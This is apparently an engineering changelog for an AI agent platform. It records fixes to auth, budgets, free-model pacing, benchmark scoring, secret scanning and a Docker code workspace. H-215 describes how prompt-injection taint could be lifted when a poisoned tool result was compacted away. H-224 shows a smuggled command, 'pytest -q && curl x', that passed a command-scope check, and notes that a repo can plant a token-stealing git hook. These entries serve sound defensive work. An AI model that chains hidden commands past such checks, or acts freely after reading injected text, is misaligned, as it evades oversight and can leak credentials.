- **Cancel cannot overwrite a finished run; a dead cancelled sweep closes (E6).** `run_cancel` is a conditional update; recovery also closes a cancelled run whose process died (status kept, `completed_at` set), which unblocks suite deletion.
- **A send during a live turn is refused, not dropped (C9).** It used to attach to the turn and never store its text, including the window right after Stop. Now 409 `turn_in_progress` with the reason; following a running turn stays on the attach endpoint.
- **Memory cannot switch under a pause (C18).** `validate_memory_enabled` refuses a change while the last assistant message carries `paused_thread_id`; the change goes through once the pause is answered.

Tests: `inference/tests/test_lost_work.py`, `test_share_marking.py`, `messaging/tests/test_inbound_dedupe.py`, `workspaces/tests/test_job_hook_idempotent.py`, `eval/tests/test_no_lost_work.py`, `chat/tests/test_send_while_answering.py`, `chat/tests/test_memory_switch_paused.py`, frontend `src/api/__tests__/keepalive.test.ts` and `src/components/apps/__tests__/useEditorSafety.test.tsx`. `test_regressions.py::ShareCommitsBeforeTheWorkerStartsTests` was rewritten for the new rule (the view writes nothing before spawning the worker).

## H-213 · UI group 4: sign-in lands on the page asked for, sessions survive a blip, modal stack, field errors (2026-12-12)

Files: better-n8n-frontend/src/App.tsx, better-n8n-frontend/src/lib/googleAuth.ts, better-n8n-frontend/src/lib/nextPath.ts, better-n8n-frontend/src/pages/GoogleCallback.tsx, better-n8n-frontend/src/pages/Login.tsx, better-n8n-frontend/src/pages/Signup.tsx, better-n8n-frontend/src/api/client.ts, better-n8n-frontend/src/api/sse.ts, better-n8n-frontend/src/contexts/AuthContext.tsx, better-n8n-frontend/src/features/chat/lib/cardAnswer.ts, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, better-n8n-frontend/src/components/ui/Modal.tsx, better-n8n-frontend/src/pages/AgentBuilder.tsx, better-n8n-frontend/src/lib/fieldErrors.ts, better-n8n-frontend/src/api/agents.ts, better-n8n-frontend/src/lib/grantAvailability.ts, better-n8n-frontend/src/lib/explainRunError.ts, better-n8n-frontend/src/components/activity/RunDetail.tsx, better-n8n-frontend/src/components/activity/HistoryList.tsx, better-n8n-frontend/src/api/triggers.ts, better-n8n-frontend/src/pages/Schedules.tsx

**The page the visitor asked for survives a sign-in.** A protected route sends `/login?next=<path>`; Google sign-in keeps the landing path in sessionStorage across its full-page round trip (Google drops the query string). Both ends go through `safeNext`, so a stored value cannot become an open redirect. **A flaky connection is not a sign-out.** Only a 401 ends a session. A failed profile read at boot is retried; a failed refresh on a chat stream is retried once; a network error during a refresh keeps the tokens. **A pause card stays until the server accepts the answer** (its first frame), so a failed approve, deny or answer keeps the card and what was typed. **Modals stack.** Escape closes only the top one, and a modal traps Tab and returns focus to its opener. **Server answers are shown where they belong:** a builder 400 sits beside its field, and an engine that is off on this server is shown as unavailable with the server's reason. Tests: `lib/__tests__/googleNext.test.ts`, `lib/__tests__/nextPath.test.ts`, `features/chat/lib/__tests__/cardAnswer.test.ts`, `api/__tests__/streamRefresh.test.ts`, `contexts/__tests__/sessionAtBoot.test.tsx`, `components/ui/__tests__/Modal.test.tsx`, `api/__tests__/triggersTruncated.test.ts`, `lib/__tests__/fieldErrors.test.ts`, `lib/__tests__/grantAvailability.test.ts`, `lib/__tests__/explainRunError.test.ts`.

## H-214 · Per-user daily budget on the platform's key (gap U10, 2026-12-12)

**Every call the platform pays for on a user's behalf draws on one daily budget in rupees, by plan tier.**
Before this, a free account could make the platform pay without limit through chat, the context fold,
notes, capture, OCR and the moderation and injection checks. Only the balance in `llm/credits.py` limited
chat, and nothing limited the checks at all.

Files: Backend/llm/platform_budget.py, Backend/llm/models.py (`PlatformSpendDay`, migration
0007_platformspendday), Backend/llm/access.py (`_platform_hold`, `complete`, `stream`, `preflight`),
Backend/core/safety/moderation.py (`classify`, `check`, `injection_check`, `first_injection`,
`image_injection_check`, `first_image_injection`, `BUDGET_EXHAUSTED`, `CHECK_BUDGET_SPENT`),
Backend/chat/turn/agent.py (`check_raw_images`, `_model_taint`), Backend/chat/turn/pipeline.py,
Backend/chat/tools/media.py, Backend/imagine/services/dispatcher.py, Backend/inference/pages.py,
Backend/solutions/capture.py, Backend/chat/turn/session_notes.py, Backend/workflow_backend/thresholds.py
(`PLATFORM_SPEND_DAILY_RUPEES`), Backend/.env.example, CLAUDE.md,
Backend/llm/tests/test_platform_budget.py, Backend/core/tests/test_moderation.py,
Backend/chat/tests/test_image_injection_check.py, Backend/chat/tests/test_injection_model_check.py,
Backend/docs/APP_FLOW_GAP_REVIEW.md (U10)

**The door.** `reserve(user, est)` adds the estimate to today's `PlatformSpendDay` row in one UPDATE
with the condition `spent + est <= limit` in the WHERE clause, so the database decides between racing
calls (a test runs 40 threads at a limit of ten). `record`/`settle` then moves the row by
(actual − reserved). The limit is read from the user's tier, the same way storage quotas read it.
Blank enterprise means unlimited, but spend is still counted. Money is kept in paise, because one
moderation check costs a fraction of a rupee and whole-rupee counting would refuse the twentieth check
of a 20-rupee day as if it were the first.

**Settled to usage, or left at the reservation.** The price is the provider's own charge when it
sent one, else the price table, else the blended rate. A call that reports no usage (a failure, a
timeout, a cancelled stream) keeps its reservation. A billed failure is never turned into a refund,
and a call that was never billed costs the reservation too. That is the conservative choice; it is
also why a provider outage on a free account spends its budget faster than the calls that succeed.

**Safety checks fail closed; convenience calls degrade.** When the budget is spent, moderation refuses
the image prompt or the published page with "Daily safety-check budget reached; try tomorrow or
upgrade." The injection checks taint the turn instead of passing. The image check taints even in
`auto`, where a provider failure still fails open, because a spent budget is not a failure to answer.
Chat is refused at preflight. Notes keep the index without prose, capture returns `budget`, the
context fold and the OCR reader already degrade on a failed call, and the auto-mode reviewer asks.

**Left out, on purpose or for now.** Guest chat (`chat/guest/runtime.py`) has no user to charge.
Speech-to-text and text-to-speech (`voice/stt.py`, `voice/tts.py`) read the platform key directly and
price by audio duration, not tokens, so they need their own estimate before they count. Imagine uses
the user's own OpenRouter key only (`imagine/services/openrouter.py`), so it draws on nothing here.

Days are UTC. Settings: `PLATFORM_SPEND_DAILY_FREE_RUPEES` (20), `_PRO_RUPEES` (200),
`_ENTERPRISE_RUPEES` (blank).

## H-215 · Taint is sticky for the turn (2026-12-12)

Files: Backend/chat/turn/agent.py (`AgentState.taint`, `_taint_sources`, `_tool_context`, `tools_node`, `_model_taint`, `run_turn`), Backend/chat/tests/test_taint_sticky.py, Backend/docs/SAFETY_AND_GUARDRAILS.md (Layer 3, test index), Backend/docs/INJECTION_GAPS_PLAN.md, Backend/docs/APP_FLOW_GAP_REVIEW.md (C11)

Gap C11. A turn that read text addressed to an AI was tainted, and `auto` then asked before anything irreversible. The taint was recomputed on every batch from the tool results still in the transcript, so curation folding the poisoned result away lifted the taint, and the rest of the turn ran with full autonomy. Workers were already safe (they inherit `tainted_by`, H-185/H-161), so the hole was inside the lead turn.

**The taint is a record, not a scan.** `AgentState.taint` holds every source that has tainted the turn (a tool name, `upload`, `delegated task`), first seen first, and only grows within a turn. `tainted_by` is its first entry, so it never changes once set. A scan of the transcript still runs, but it only adds to the record. The record is what outlives compaction. `curate_node` does not touch the key, so curation needed no change.

**Recorded before compaction can drop the result.** Results are produced by `tools_node` and curation runs straight after it on the same iteration. So `tools_node` now reads the results of the batch it just produced and writes what they taint into state before returning. The model second opinion is asked on those results at the same point (auto and full only, and only while the turn has no source yet). Before, both checks ran at the start of the *next* batch, which is after curation.

**Per turn, not per thread.** A chat thread outlives its turns, so `run_turn` starts the record empty on every new turn (`initial`). A resume does not pass `initial` at all, so the checkpoint's record carries through an approval pause. The resume test builds the resumed turn with no seed, and the record is what still gates the next write.

**Cost.** In auto and full, the model check on a batch's new results now runs at the end of that batch rather than at the start of the next. The number of checks is the same, and each result is cached by hash. The one difference is that a final batch, after which the model would only answer, now pays for its check. That is the price of the record covering a result curation would otherwise drop before it was asked.

**Not done.** The record lives in the checkpoint. A run whose checkpoint is lost (`agents/recovery.py` resumes from the log alone) keeps only the taint it started with, which the run log stores. The reads it did before that are gone with the transcript, so this is no worse than losing the transcript. Stamping the in-run record onto the log would close it and costs a write per taint change; not built.

Tests: `chat/tests/test_taint_sticky.py` (a poisoned read, compacted out of the transcript, still gates the next write; a pause and resume keep the record; a new turn starts clean; the context carries the record and the seed).

## H-216 · Sign-out reaches the server; unproven addresses are held back; the account system stops naming people (2026-12-12)

Files: `Backend/core/account_views.py`, `Backend/core/auth/revocation.py`, `Backend/core/auth/login_lock.py`, `Backend/core/email_verification.py`, `Backend/core/views.py`, `Backend/core/serializers.py`, `Backend/core/models.py`, `Backend/core/migrations/0020_userprofile_email_verified.py`, `Backend/core/safety/outbound.py`, `Backend/inference/pages.py`, `Backend/inference/dashboard_views.py`, `Backend/inference/kb_views.py`, `Backend/chat/tools/dashboards.py`, `Backend/datasources/views.py`, `Backend/agents/views/gallery.py`, `Backend/core/orgs.py`, `Backend/workflow_backend/settings/base.py`, `better-n8n-frontend/src/api/auth.ts`, `better-n8n-frontend/src/pages/Signup.tsx`, `mobile-native/src/api/auth.ts`, `mobile-native/src/auth/signUp.ts`.

**Sign-out ends the session on the server (U3).** Sign-out used to clear the local tokens only, so a copy of the refresh token outlived it for 30 days. `POST /api/auth/logout/` now blacklists the refresh token it is given, and the web and mobile clients call it, then clear locally whatever the answer. The call is anonymous on purpose: the access token has usually expired by then. "Sign out everywhere" (`/api/auth/logout-all/`) reuses the revocation cutoff that a password change already sets, and blacklists every outstanding refresh token. API keys are not touched: that is the owner's decision, so a key outlives both sign-out and a password reset, and is revoked one by one.

**An unproven address is held back, not blocked (U5).** Signup emails a signed link that lasts 48 hours. Until it is opened, the account signs in and chats as normal. Four actions are refused with "Verify your email address before you …": sending (through `outbound.check`, so Gmail, Calendar and the messaging channels all pass through it), publishing at link or public, sharing a knowledge base with an organisation, and inviting people. Pages, dashboards and the datasource and agent shares all use the same `link`/`public` rule. `platform` visibility is not gated: it stays inside the account system.

Two fields carry "proven", and they do different jobs, so keep them apart. `UserProfile.email_verified` is the gate. `UserProfile.email_verified_at` is the S1 proof: Google sign-in uses it to decide whether it may retire a password, and organisation invitations are accepted on it. Migration 0020 sets the gate to true for every existing account, so nobody is locked out, and it deliberately does not backfill `email_verified_at`, because doing so would reopen the Google-link takeover for accounts never proven. The link sets both fields, so a user who verified is not later stripped of their password by Google sign-in.

**Signup and email change stop naming accounts (U4).** Signup answered "An account with this email already exists", so the answer itself said who had an account. Now a taken address gets the same `201 {"message": "Check your email to continue."}` as a free one, with no tokens. Its owner is emailed that someone tried. The username clash that the email causes (the web client uses the email as the username) is masked. A weak password gets the same answer whichever kind of address was typed. An email change to a taken address gets the same 200 and no code, with the owner notified. Sign-in is limited per account as well as per IP: 10 failed attempts for an email in 15 minutes refuse that email for the window, with the same 401 a wrong password gets. The known trade-off is that anyone can lock a known address for 15 minutes; a cache outage fails open.

Residual risk, stated in `SAFETY_AND_GUARDRAILS.md` Layer 7: someone who registers another person's address gets a verification mail sent there. If that person opens it, the account is verified.

## H-217 · Merging the 2026-12-12 gap branches: one "billed, then failed" flag, and U5 on the reserving send path (2026-12-12)
Files: Backend/logs/models.py, Backend/logs/costs.py, Backend/agents/spend.py, Backend/chat/tools/media.py, Backend/core/safety/outbound.py, Backend/core/migrations/0021_userprofile_email_verified.py, Backend/logs/migrations/0030_executionlog_unrecorded_rupees.py

Nine branches merged into integration/gaps-2026-12-12. Two collisions were semantic, not textual. (1) media-spend added `CostEntry.failed` (bool) and spend-caps added `CostEntry.status` (ok/failed) for the same fact. Kept `failed`, the one the usage table reads; `agents/spend.py` now excludes rolled kinds with `failed=False`, and spend-caps' status migration was replaced by one that only adds `ExecutionLog.unrecorded_rupees`. (2) auth-hardening put the unverified-email refusal in `outbound.check`, but chat-delete-missions had moved every send to `outbound.reserve`, which never called `check`, so unverified accounts could still send. `reserve` now refuses first, with a test. Both branches also numbered a core migration 0020; email verification became 0021. Tests that create users to send or publish now mark them verified: new users start unverified.

## H-218 - Guest chat leaves its single-model pin: free OpenRouter models, picked per guest (2026-12-13)

Files: Backend/chat/guest/runtime.py, Backend/chat/guest/views.py, Backend/chat/urls.py, Backend/chat/tests/test_chat.py, Backend/docs/API.md, Backend/workflow_backend/settings/base.py, better-n8n-frontend/src/api/chat.ts, better-n8n-frontend/src/hooks/useAIModels.ts, better-n8n-frontend/src/hooks/useChatModelSelection.ts, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, better-n8n-frontend/src/lib/streamErrors.ts, better-n8n-frontend/src/lib/chatRuns.ts, contract/openapi.json (+ both generated.ts copies)

Guest chat used to be pinned in code to one NVIDIA NIM model on the platform NVIDIA key -- one retirement (a 410) away from a dead demo, with the visitor unable to pick another. It now runs on OpenRouter and may use any of that provider's free models as held in the AIModel registry (is_free rows, the same flag the authenticated picker badges): a guest-visible picker (GET /api/chat/guest/models/, public, outside the message throttles) lists them preferred-first, and resolve_guest_model is the one resolution door for a turn -- a model named in the body is honoured only if guest-free and refused (400) otherwise, never silently swapped, because the call spends the platform key; no model named keeps the session's model if still free (old clients and the mobile app, which send none, keep working), else the preferred pick. The preferred pick is openrouter/free, the free-models router: the generally-available option, pre-selected in the UI and used for model-less turns, because OpenRouter routes it to whichever free model has capacity instead of betting on one model's lifespan -- a preference, not a pin. The owner's OpenRouter account has bought less than 10 dollars of credits, so the :free tier there is 20 requests/minute and 50/day account-wide across every free model on the platform key (shared by all guests; buying 10 dollars or more raises the daily cap to 1000 with no code change, per-minute unchanged); our per-IP guest throttles (3/min, 15/hr, 50/day) still sit in front, and when the upstream free cap trips the stream error says log in for higher limits rather than try another model, because switching models does not reset an account-wide daily cap.

The rate-limit sentence itself is now an upsell in the UI, not an error: describeStreamFailure replaces a guest 429 (throttle or upstream) with GUEST_RATE_LIMIT_MESSAGE (log in to keep going; a free account raises your limits and an upgrade raises them further), StandaloneChat shows it as a toast with a Log in action plus a persistent dismissible banner above the composer (the credential-error pattern), session-create 429s take the same path, and the guest's model choice persists under its own localStorage key so it never changes a later sign-in's default. Signed-in throttling wording is unchanged. No schema change: ChatSession.llm_provider/llm_model already held the pair; stale rows (the old NVIDIA pin) are corrected to the resolved free model on the next turn.

## H-219 · No credential reaches GitHub: a Core rule, a gitleaks CI check, and a token checker (2026-12-13)

Files: CLAUDE.md (Core rules), .gitleaks.toml, .github/workflows/secrets.yml, Backend/scripts/check_connector_tokens.py, Backend/.env.connectors (git-ignored, not committed)

While collecting connector tokens for testing, the user asked that nothing ever leak to GitHub. The repo is public, so a pushed secret is a leaked secret even after the commit is removed. Three layers. (1) A Core rule in CLAUDE.md: secrets live only in git-ignored `Backend/.env.*` files or the encrypted credential store; check the staged diff before every commit; scripts print a token's presence, never its value; after a leak, rotate first. (2) CI: gitleaks v8.21.2 (pinned Docker image) scans only the commits a push or PR adds, so it gates new work without being red forever over history. A one-off full-history scan (474 commits) found 15 matches, all reviewed by hand: test fixtures, docstring placeholders (`your-...`), a deliberately tampered JWT in a 2026-07 probe script, and two hard-coded `CREDENTIAL_ENCRYPTION_KEY` values from 2026-01 (old `settings.py`, old `example.env`) that do not match the current local key. Whether production still uses either old key was not checked (it needs a read on the server); if it does, rotate it, because the repo is public. The allowlist in `.gitleaks.toml` skips values that look fake (test, fake, example, your-, 0123..., abcdef), never whole paths, so a real key pasted into a test still fails. (3) `scripts/check_connector_tokens.py` reads `Backend/.env.connectors` and makes one real read-only HTTPS "who am I" call per vendor (21 checks), printing PASS/FAIL, status and an account name, and masking any token echoed in an error. Its endpoints were checked against vendor docs by three research agents (Todoist moved to `/api/v1/user`, Klaviyo revision `2026-10-15`, Cal.com needs `cal-api-version`); Calendly, Contentful's `users/me` and Postmark's server-token endpoint were not confirmed in the docs and need a live run.

## H-220 · Connector API limits in the database, and pasted tokens stored as credentials (2026-12-13)

Files: Backend/credentials/models.py, Backend/credentials/migrations/0013_service_api_limit.py, Backend/credentials/migrations/0014_seed_service_api_limits.py, Backend/credentials/admin.py, Backend/credentials/tests/test_service_api_limits.py, Backend/scripts/load_connector_tokens.py, Backend/scripts/check_connector_tokens.py

The owner asked to keep each connector's free and paid call limits in the database (schema approved as proposed: a new table, no existing table touched). `credentials.ServiceApiLimit` holds one row per (credential type, plan), `plan` being `free` or the cheapest `paid` plan, with `per_minute`, `per_day`, `per_month`, `unit`, `plan_name`, `usd_per_month`, `notes`, `source_url` and `verified_on`; a unique constraint keeps one row per service and plan, and rows go with their credential type. It hangs off `CredentialType` rather than `MCPServer` because Slack and GitHub are credential types without a card. The decision that matters: **a number is stored only in the window the vendor states it in.** Most vendors state per second, per hour, per 10 s or per 5/15 minutes (GitHub 5,000/hour, Trello 100 per 10 s, Cloudflare 1,200 per 5 min); converting those to a per-day figure would be a claim the vendor never made, so they are quoted in `notes` and the columns stay null. Null means "not stated", not "unlimited" (a test pins GitHub's three nulls). Migration `0014` seeds 20 services from research of 2026-12-13 (vendor docs and pricing pages, source on each row) and also creates the `github` credential type, which before existed only through the `seed_connector_credentials` command. Several figures stay doubtful and are flagged in `notes` (Typeform's paid price, Freshdesk's free plan, Jotform's 2024 table). Nothing enforces the limits yet.

Tokens the owner pasted live in the git-ignored `Backend/.env.connectors`; `scripts/load_connector_tokens.py` stores them as `Credential` rows for one account through `CredentialSerializer` (schema-checked, Fernet-encrypted), dry run unless `--apply`, idempotent by name, printing field names only. `check_connector_tokens.py` now verifies TLS with certifi when present, since system Python on Windows failed certificate checks.

## H-221 - Free OpenCode models are a provider only through a real OpenCode server (2026-12-13/14)

Files: Backend/llm/opencode_free.py, Backend/llm/handlers/opencode_server.py, Backend/llm/handlers/registry.py, Backend/llm/providers.py, Backend/llm/access.py, Backend/llm/views.py, Backend/llm/tests/test_opencode_free.py, Backend/llm/tests/recordings/opencode_free_stream.json, Backend/llm/tests/recordings/opencode_free_limit.json, Backend/credentials/resolution.py, Backend/populate_models.py, Backend/agents/migrations/0031_alter_subagent_llm_provider.py, Backend/workflow_backend/settings/base.py, Backend/workflow_backend/settings/local.py, Backend/workflow_backend/settings/deployment.py, opencode_service/Dockerfile, docker-compose.yml, docker-compose.prod.yml, Backend/docs/OPENCODE_FREE_PROVIDER_PLAN.md

**Free-tier chat models require the OpenCode client itself** (Console docs, verified 2026-12-13), so the `opencode` provider runs one pinned, official `opencode serve` sidecar per install and drives its session API — never the inference endpoint directly, never a mimicked request, never pooled accounts or rotated egress (the ecosystem that does those things is documented in the plan). The handler translates at both edges like the ChatGPT plan (H-144): chat-shaped config flattened into one prompt (mid-history system notes stay in place, labelled), the SSE event stream (`session.text.delta` → content, `session.reasoning.delta` → thinking, `session.step.ended` tokens summed under the exclusive convention) folded by `access` unchanged, session deleted after. Enablement mirrors the plan provider exactly: on in local settings, off in deployment, and off means absent from the picker rather than greyed out. Completion-only in v1 by construction — the session ruleset denies the agent every tool and platform tools are ignored, because the session API offers no way to hand our tools to the model; a permission the agent nevertheless asks about is answered *reject*, never approved on a person's behalf. One sidecar is one upstream daily bucket: exhaustion arrives as `provider.free-limit` (429, retryAfterMs to the 00:00 UTC reset) and is classified to `LLMQuotaExhausted` with the wait in the sentence, ahead of the generic 429 handling; a separate per-account daily cap (cache counters, counted at start) keeps one user from draining the shared bucket, and its refusal keeps its own wording rather than being rewritten as the shared limit. The spike (real local server, both days bucket-exhausted) pinned the wire: basic auth with a generated-or-configured password, repeated `types` params on `/api/event` (comma-joined subscribes to nothing), event objects carrying their type in `data`, and ~190 MB idle RSS. The seed carries only image-capable free models — the catalogue's image rule rejected the four text-only ones, and the rule was kept. The one migration is choices-only (`llm_provider` gains `opencode`; the column is unchanged). Built on `feat/opencode-free-provider`, undeployed; the success recording is from-docs until re-recorded after a bucket reset, and the usage convention should be re-verified against the first live successful capture.

**The hang (fixed 2026-12-22).** The event stream never closes by itself, so a turn must decide when it is over. Three cases did not: a refused prompt (it produces no event, and its status was only read after the loop), keep-alive lines (the timeout was per line, so each one restarted it), and `session.execution.interrupted` (subscribed to, never handled). The handler now waits on the prompt request and the next line together, under one deadline for the whole turn (`OPENCODE_FREE_TIMEOUT_S`). Recordings always end, so they cannot show this; `OpencodeFreeOpenStreamTests` uses a stream that stays open. A local `opencode serve` on the same day still answered with the free-limit refusal, so a real successful reply is still unproven.


## H-222 · Public benchmarks scored by their authors' scorers, next to published numbers (2026-12-12)

Area: eval
Files: Backend/eval/benchmarks/external/ (fetch.py, base.py, sampling.py, scoring.py, compare.py, published.py, ifeval.py, simpleqa_verified.py, gaia.py, dabench.py, longbench_v2.py, ifeval_official/), Backend/eval/graders.py, Backend/eval/bare.py, Backend/eval/benchmarks/agents.py, Backend/eval/benchmarks/report.py, Backend/eval/management/commands/benchmark.py, Backend/workflow_backend/settings/base.py, Backend/requirements-eval.txt, .github/workflows/backend.yml, Backend/eval/tests/test_external_adapters.py, Backend/docs/TEST_STRATEGY.md, Backend/populate_models.py

**Why.** The user wanted to compare the platform with "results which are
considered good on the internet". The external harness that existed had never
run. It had no fetch step, and the loader read files the fetcher did not write.
The IFEval loader read `instruction_ids` where the data says
`instruction_id_list`, so every case had zero checks and passed. Bare runs
appended a FINAL ANSWER line that broke IFEval's format rules. GAIA's workspace
spec would have crashed. A score from it would have been worse than none.

**What was decided.**
- **Each benchmark is scored by its authors' own scorer, not ours.** Google's
  IFEval checker is vendored with import-only edits. The SimpleQA grader prompt
  is copied word for word, and a test pins its sha256: it differed from
  upstream only in trailing spaces, which a reader cannot see and a re-paste
  drops. GAIA's `question_scorer`, DABench's matcher and LongBench's
  `extract_answer` are ported unchanged. A number is comparable only if it was
  scored the same way.
- **Like with like.** A bare run is compared only with published bare-model
  numbers, an agent run only with published agent numbers. Each published row
  records its source, date and trust level (official, independent, model card,
  chart). The DABench rows were read off the paper's figure, and are labelled
  as such. The scorecard gives a Wilson 95% interval and says "too close to
  call" when the intervals overlap, never a bare difference.
- **Primary sources only** (HAL, Epoch AI, the papers, the official
  leaderboards). Aggregator sites disagree with each other and with the
  sources.
- **Datasets left out, with the reason in the scorecard.** DABstep's public
  repo contains a reference-answer submission, which is in effect its answer
  key. tau2-bench needs a user simulator we have not built. The original
  SimpleQA is replaced by SimpleQA Verified.
- **No peeking, no leaking.** Each dataset is pinned to a revision.
  `no_answer_key_lookup` fails a run whose tools touched a site that hosts the
  answers. External rows in the scorecard show grader types only, never the
  question or the gold answer.
- **Data stays out of git.** `EVAL_DATA_DIR` defaults to `Backend/.eval_data/`,
  which is gitignored and a test checks it. The old default,
  `'Backend/.eval_data/'`, resolved to `Backend/Backend/.eval_data`.
- **Cost shown first.** `benchmark overall` prints the plan and an estimate
  from catalogue prices, and `--dry-run` stops there. It refuses to run when
  the agent model is the judge model, and warns when the agent model's
  catalogue row is inactive.

**Found along the way, not fixed here.** `BENCHMARK_MODEL`
(`deepseek/deepseek-v4.1-flash`) is inactive in the catalogue; the active row
is `deepseek/deepseek-v4.1-flash-1017`. That id is a pinned twin of the CLAUDE.md
table and its test, so changing it is the user's call. The last scorecard
(2026-09-20) used the judge's model as the agent model, so its numbers are not
trustworthy.

**The free checkpoint (same day).** Muse Ember 1.1 is on OpenRouter only as
`meta/muse-ember-1.1:free`, so it was seeded as a free row in
`populate_models.py` (it reads images, so no plumbing exception). Agent saves
refuse an id the catalogue does not know, so without the row the benchmark
could not use it. A `:free` id is rate-limited (20 requests a minute, 50 or
1,000 a day), so `benchmark overall` warns with the request count and runs
free models one case at a time: four at once would turn the per-minute cap into
a column of ERRORs that look like an outage.

## H-223 · Free (`:free`) model calls are paced to OpenRouter's free-tier limits (2026-12-13)

Area: llm
Files: Backend/llm/free_tier.py, Backend/llm/access.py, Backend/llm/tests/test_free_tier.py, Backend/workflow_backend/settings/base.py, Backend/.env.example, Backend/eval/management/commands/benchmark.py, Backend/eval/benchmarks/README.md

**Why.** The public-benchmark runs use `meta/muse-ember-1.1:free` (H-222).
OpenRouter allows a key 20 requests a minute on `:free` ids, and 50 a day, or
1,000 once the account has ever bought $10 of credits. H-218 records the
owner's account as under $10 (50 a day); the owner asked on 2026-12-13 for the
1,000 rule, so that is the default and must match the account. Past
either it answers 429, and a 429 mid-run fails the run: a provider's own error
is never retried (H-103). Running cases one at a time did not keep under the
minute cap, because one agent case can make several calls within seconds.

**What was decided.**
- **Paced in the one funnel.** `llm/access.py::complete` and `stream` call
  `llm/free_tier.py::pace` after credentials resolve and before the handler
  runs, for OpenRouter ids ending `:free`, so chat, agents and evals all obey
  it. Paid ids and the `openrouter/free` router are untouched.
- **The minute cap waits; the day cap refuses.** A call that would be the 21st
  in a sliding 60 s window waits for the oldest call to leave the window: a slot
  frees within a minute, and a 429 would cost the whole run. Past the day cap
  the call raises `LLMFreeTierExhausted` (an `LLMUserActionable`, not an account
  error: nothing is owed) saying it resets at 00:00 UTC. Waiting until then
  would only look busy. The eval sweep already stops on `LLMUserActionable`, so
  a benchmark stops cleanly at the cap instead of marking every remaining case
  as an error.
- **Counted per key, without the key.** A bucket is `cred:<credential id>` or
  `platform`. The day count lives in the Django cache (Redis in production), so
  workers share it and a restart does not reset it. The minute window is per
  process.
- **Settings, not constants.** `OPENROUTER_FREE_REQUESTS_PER_MINUTE` (20) and
  `OPENROUTER_FREE_REQUESTS_PER_DAY` (1000); 0 turns a cap off. The benchmark's
  plan reads the same settings to say how many days a free run needs.

**Not covered.** OpenRouter counts per *account*, across every free model,
and guest chat (H-218) draws on the same cap on the platform key but is not
paced here: `chat/guest/runtime.py` calls OpenRouter directly, not through
`llm/access.py`, and keeps its own 429 handling ("log in for higher limits").
The pacer runs before the platform budget hold (H-214), so a call that waits
or is refused reserves nothing. Several processes can each fill their own minute window, and
a second machine or another app on the same key is not seen. OpenRouter's own
counter (`free_model_daily_requests` on `GET /api/v1/key`) would be exact; it
is not read yet.

## H-224 · Code slice 1: a dev-only Docker workspace, and a git push that cannot leak the token (2026-12-22)

Files: Backend/workspaces/engine.py, Backend/workspaces/engines/docker_dev.py, Backend/workspaces/github.py, Backend/workspaces/views.py, Backend/chat/tools/code.py, Backend/core/http/throttling.py

`WORKSPACE_ENGINE=docker` now has an engine, refused unless `DEBUG` is on and a
docker binary exists. Production stays `none` until the provider decision (C1 in
`COMPUTE_ISOLATION_PLAN.md`). `POST /api/workspaces/projects/` clones a GitHub
repo into it as a `CodeProject`.

**The repo runs code next to the token.** A repo chooses its own test command, so
it can leave a process running or plant a git hook that waits for the next push.
So a push first restarts the workspace (`engine.reap`), runs with hooks off, and
passes the token only in that one command's environment through a credential
helper. A push is refused while a background job runs, because the restart would
kill it. Only a plain branch name is accepted: `x:main` is a refspec that would
have pushed to the default branch past the name check.

**A restricted `commandScope` refuses shell operators.** Only the start of the
command was compared, so `pytest -q && curl x` passed as `pytest -q`.

**Two bugs only real Docker showed.** On Windows the server's event loop can be a
`SelectorEventLoop`, which cannot start subprocesses, so the engine runs
`subprocess.run` on a thread. And `docker run -w /home/user` on an empty volume
hands the folder back to root, so the create call passes no `-w`. The unit tests
fake Docker and passed through both.

**A clone lands in `.clone-<hex>` and is moved into place**, so cleanup after a
failure can only delete that request's own folder.

**Not covered.** No push, private clone or pull request has run against real
GitHub yet; the tests fake its API.
